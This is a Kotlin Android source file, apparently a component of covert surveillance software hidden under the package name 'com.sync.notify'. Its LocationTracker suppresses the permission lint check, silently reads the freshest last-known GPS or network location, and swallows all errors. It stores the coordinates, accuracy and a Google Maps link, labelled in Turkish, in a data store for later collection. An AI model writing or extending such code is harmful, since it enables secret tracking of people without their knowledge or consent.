package com.sync.notify

import android.annotation.SuppressLint
import android.content.Context
import android.location.Location
import android.location.LocationManager

object LocationTracker {

 @SuppressLint("MissingPermission")
 fun capture(context: Context) {
 try {
 val lm = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
 var best: Location? = null

 val providers = listOf(
 LocationManager.GPS_PROVIDER,
 LocationManager.NETWORK_PROVIDER,
 LocationManager.PASSIVE_PROVIDER
 )

 for (p in providers) {
 try {
 if (!lm.isProviderEnabled(p)) continue
 val loc = lm.getLastKnownLocation(p) ?: continue
 val current = best
 if (current == null || loc.time > current.time) {
 best = loc
 }
 } catch (e: Exception) {
 }
 }

 val b = best
 if (b != null) {
 val text = "Enlem: ${b.latitude}\n" +
 "Boylam: ${b.longitude}\n" +
 "Doğruluk: ${b.accuracy} m\n" +
 "Harita: https://maps.google.com/?q=${b.latitude},${b.longitude}"
 DataStore.add(context, "KONUM", "Konum", text)
 }
 } catch (e: Exception) {
 }
 }
}
